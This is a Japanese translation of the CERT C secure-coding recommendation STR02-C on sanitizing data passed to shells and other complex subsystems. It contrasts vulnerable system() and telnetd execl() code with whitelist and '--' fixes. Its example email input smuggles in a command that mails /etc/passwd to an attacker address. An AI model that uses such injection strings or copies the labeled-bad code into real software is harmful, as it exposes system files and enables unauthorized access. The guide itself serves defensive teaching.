---
title: "STR02-C. 複雑なサブシステムに渡すデータは無害化する"
description: ""
legacy: true
lastUpdatedDate: "2020-06-16"
tags:
  - cwe-20
  - klocwork
  - cwe-116
  - fortify
  - recommendation
  - rose-nonapplicable
  - cwe-78
  - str
  - sidebar
  - android-applicable
---

複雑なサブシステムに渡される文字列データには特殊文字を使用することができるが、この特殊文字はコマンドまたはアクションを引き起こし、ソフトウェアの脆弱性を招く可能性がある。そのため、文字列が解釈されるコンテキストにおいて無害となるように、複雑なサブシステムに渡されるすべての文字列データを無害化する必要がある。

複雑なサブシステムの例を以下に示す。

- `system()` または類似の関数の呼び出しによるコマンドプロセッサ(「ENV03-C. 外部プログラムを呼び出す際は環境を無害化する」も参照)
- 外部プログラム
- リレーショナルデータベース
- サードパーティ製の市販のコンポーネント(エンタープライズリソースプランニングサブシステムなど)

## 違反コード

データの無害化を行うには、渡されるデータとサブシステムの機能について理解する必要がある。John Viega と Matt Messier は、電子メールのアドレスをバッファに入力してこの文字列を `system()` の呼び出しのための引数として使用するアプリケーションの例を示している。

::code-block{quality="bad"}
``` c
sprintf(buffer, "/bin/mail %s < /tmp/email", addr);
system(buffer);
```
::

当然、ユーザが次の文字列を電子メールのアドレスとして入力することにはリスクがある。

``` c
bogus@addr.com; cat /etc/passwd  | mail some@badguy.net
```

`system()` の呼び出しについての詳細は、「ENV03-C. 外部プログラムを呼び出す際は環境を無害化する」と「ENV04-C. コマンドプロセッサが必要ない場合は system() を呼び出さない」を参照すること。

## 適合コード

有効なデータは受け入れられ、危険を及ぼす可能性のあるデータは排除または無害化されるようにする必要がある。こうすることは、有効な文字または文字列がサブシステムに対して特別な意味を持っている場合は難しいこともあり、文法に照らしてデータを検証しなければならないこともある。重複がない場合、データから危険な文字を削除するためにホワイトリストを使用することができる。

データの無害化のためのホワイトリストアプローチでは、使用可能な文字のリストを定義し、使用不能な文字を除外する。有効な入力値のリストは通常、予測可能で管理可能な、正しく定義された一連のサイズである。Wietse Wenema によって記述された `tcp_wrappers` パッケージに基づくこの例では、ホワイトリストアプローチを示す。

::code-block{quality="good"}
``` c
static char ok_chars[] = "abcdefghijklmnopqrstuvwxyz"
                         "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
                         "1234567890_-.@";
char user_data[] = "Bad char 1:} Bad char 2:{";
char *cp = user_data; /* カーソルを文字列に合わせる */
const char *end = user_data + strlen( user_data);
for (cp += strspn(cp, ok_chars); cp != end; cp += strspn(cp, ok_chars)) {
  *cp = '_';
}
```
::

ホワイトリストの利点は、文字列にプログラマが安全と考える文字のみが含まれるようにできることである。ホワイトリストではプログラマが使用可能な文字のみを特定すればよいため、使用不能なすべての文字をトラップするブラックリストよりも推奨できる。これにより、プログラマは、攻撃者がセキュリティチェックを迂回するために使用する文字に対して払う注意を軽減することができる。

## 違反コード

以下のコード例は \[VU#881872] から抜粋したもので、リモートの攻撃者が特権によりシステムにログオンすることを許可する Sun Solaris TELNET デーモン(`in.telnetd`)の脆弱性を示したものである。

`in.telnetd` の脆弱性のため、`execl()` の呼び出しにより `login` プログラムが呼び出される。呼び出し時に、`login` プログラムへの引数として、信頼できない情報源(`USER` 環境変数)から無害化されていないデータが渡される。

::code-block{quality="bad"}
``` c
(void) execl(LOGIN_PROGRAM, "login",
  "-p",
  "-d", slavename,
  "-h", host,
  "-s", pam_svc_name,
  (AuthenticatingUser != NULL ? AuthenticatingUser :
  getenv("USER")),
  0);
```
::

この場合、攻撃者は `USER` 環境変数を文字列に設定することにより(これは `login` プログラムによる追加のコマンドラインオプションと解釈される)、システムへの認証されていないアクセスが可能になってしまう。このような攻撃を*引数インジェクション*と呼ぶ。

## 適合コード

以下の適合コードでは、`execl()` の呼び出し内で `getenv("USER")` を呼び出す前に引数 `"--"` を挿入する。

::code-block{quality="good"}
``` c
(void) execl(LOGIN_PROGRAM, "login",
  "-p",
  "-d", slavename,
  "-h", host,
  "-s", pam_svc_name,
  "--",
  (AuthenticatingUser != NULL ? AuthenticatingUser :
  getenv("USER")), 0);
```
::

`login` プログラムではコマンドラインの引数の解析のためにPOSIX `getopt()` 関数が使用され、`"--"` (ダブルダッシュ)オプションが出現すると `getopt()` の引数リストでのオプションの解釈が停止するため、攻撃者は `USER` 変数を使用して追加のコマンドラインオプションを組み込むことができない。対象となる文字列の解釈の動作は無害となるため、これはこのコンテキストで信頼できないユーザデータを無害化するための有効な方法といえる。

`execl()` の呼び出しではシェルコマンドインタプリタが呼び出されないため、コマンドインジェクションは発生しない(ENV04-C. 「コマンドプロセッサが必要ない場合は system() を呼び出さない」を参照)。

## リスク評価

複雑なサブシステムに渡されたデータを無害化できないと、インジェクション攻撃、データの完全性の問題、機密情報の消失につながる可能性がある。

| レコメンデーション | 深刻度 | 可能性 | 修正コスト | 優先度 | レベル |
| --- | --- | --- | --- | --- | --- |
| STR02-C | 高 | 高 | 中 | **P18** | **L1** |

### 自動検出（最新の情報は[こちら](https://cmu-sei.github.io/secure-coding-standards/sei-cert-c-coding-standard/recommendations/characters-and-strings-str/str02-c/#STR02-C.Sanitizedatapassedtocomplexsubsystems-AutomatedDetection)）

| ツール | バージョン | チェッカー | 説明 |
| --- | --- | --- | --- |
| Coverity | 6.5 | **TAINTED_STRING** | 実装済み |
| Fortify SCA | 5.0 |  |  |
| [Klocwork](https://www.securecoding.cert.org/confluence/display/seccode/Klocwork+Cross+Reference) | V. 9.1 | **NNTS.TAINTED** **SV.TAINTED.INJECTION** |  |

## 関連するガイドライン

|  |  |
| --- | --- |
| CERT C++ Secure Coding Standard | STR02-CPP. Sanitize data passed to complex subsystems |
| CERT Oracle Secure Coding Standard for Java | IDS00-J. Sanitize untrusted data passed across a trust boundary |
| [MITRE CWE](http://cwe.mitre.org/) | [CWE-88](http://cwe.mitre.org/data/definitions/88.html), Argument injection or modification<br />[CWE-78](http://cwe.mitre.org/data/definitions/78.html), Failure to sanitize data into an OS command (aka "OS command injection") |

## 参考資料

|  |  |
| --- | --- |
| \[[ISO/IEC 9899:2011](https://cmu-sei.github.io/secure-coding-standards/sei-cert-c-coding-standard/back-matter/aa-bibliography/#AA.Bibliography-ISO-IEC9899-2011)] | Section 7.22.4.8, "The System Function" |
| \[Viega 2003] |  |
